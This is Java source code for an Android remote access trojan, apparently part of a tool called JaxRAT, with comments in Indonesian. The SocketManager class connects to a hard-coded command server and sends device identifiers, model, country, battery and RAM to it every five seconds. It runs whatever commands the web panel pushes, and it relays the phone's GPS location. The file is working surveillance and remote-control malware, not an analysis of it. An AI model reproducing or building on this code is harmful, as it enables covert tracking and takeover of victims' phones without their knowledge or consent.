package com.ezax.agent;

import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import io.socket.client.IO;
import io.socket.client.Socket;
import io.socket.emitter.Emitter;
import org.json.JSONObject;
import java.net.URISyntaxException;
import java.util.Locale;

public class SocketManager {
    private static Socket mSocket;
    private static final String SERVER_URL = "http://192.168.1.61:5000"; 
    private static Handler pingHandler = new Handler(Looper.getMainLooper());
    private static Context appContext;

    public static void connect(final JaxRATService service) {
        appContext = service.getApplicationContext();
        try {
            mSocket = IO.socket(SERVER_URL);
            
            mSocket.on(Socket.EVENT_CONNECT, new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    Log.d("JXR_SOCKET", "Terhubung ke Server JXR!");
                    kirimDataDevice(); // Kirim data pertama kali
                    startPing(); // Mulai ping tiap 5 detik
                }
            });

            mSocket.on(Socket.EVENT_DISCONNECT, new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    Log.d("JXR_SOCKET", "Terputus dari Server.");
                    stopPing();
                }
            });

            mSocket.on("kirim_perintah_dari_web", new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    if (args.length > 0 && args[0] != null) {
                        String data = args[0].toString();
                        service.executeCommand(data);
                    }
                }
            });

            mSocket.connect();
        } catch (URISyntaxException e) {
            Log.e("JXR_SOCKET", "URL Error", e);
        }
    }

    private static void kirimDataDevice() {
        try {
            JSONObject deviceInfo = new JSONObject();
            deviceInfo.put("device_id", "HP-" + Build.SERIAL.substring(0, Math.min(Build.SERIAL.length(), 6)));
            deviceInfo.put("device_name", Build.MANUFACTURER + " " + Build.MODEL);
            deviceInfo.put("android_version", Build.VERSION.RELEASE);
            deviceInfo.put("country", new Locale("", Locale.getDefault().getCountry()).getDisplayCountry());
            
            IntentFilter ifilter = new IntentFilter(Intent.ACTION_BATTERY_CHANGED);
            Intent batteryStatus = appContext.registerReceiver(null, ifilter);
            int level = batteryStatus != null ? batteryStatus.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) : 0;
            deviceInfo.put("battery", level);
            
            long totalRam = getTotalRAM(appContext);
            deviceInfo.put("ram", totalRam + "GB");
            
            mSocket.emit("device_connect", deviceInfo);
            Log.d("JXR_SOCKET", "Data device dikirim ke server.");
        } catch (Exception e) {
            Log.e("JXR_SOCKET", "Gagal ambil info device", e);
        }
    }

    private static void startPing() {
        pingHandler.postDelayed(new Runnable() {
            @Override
            public void run() {
                if (mSocket != null && mSocket.connected()) {
                    kirimDataDevice(); // Kirim ulang data tiap 5 detik
                    pingHandler.postDelayed(this, 5000);
                }
            }
        }, 5000);
    }

    private static void stopPing() {
        pingHandler.removeCallbacksAndMessages(null);
    }

    private static long getTotalRAM(Context context) {
        android.app.ActivityManager actManager = (android.app.ActivityManager) context.getSystemService(Context.ACTIVITY_SERVICE);
        android.app.ActivityManager.MemoryInfo memInfo = new android.app.ActivityManager.MemoryInfo();
        actManager.getMemoryInfo(memInfo);
        return memInfo.totalMem / (1024 * 1024 * 1024);
    }

    public static void emitGps(JSONObject gpsData) {
        if (mSocket != null) mSocket.emit("kirim_gps_ke_web", gpsData);
    }

    public static void disconnect() {
        stopPing();
        if (mSocket != null) { mSocket.disconnect(); mSocket.off(); }
    }
}
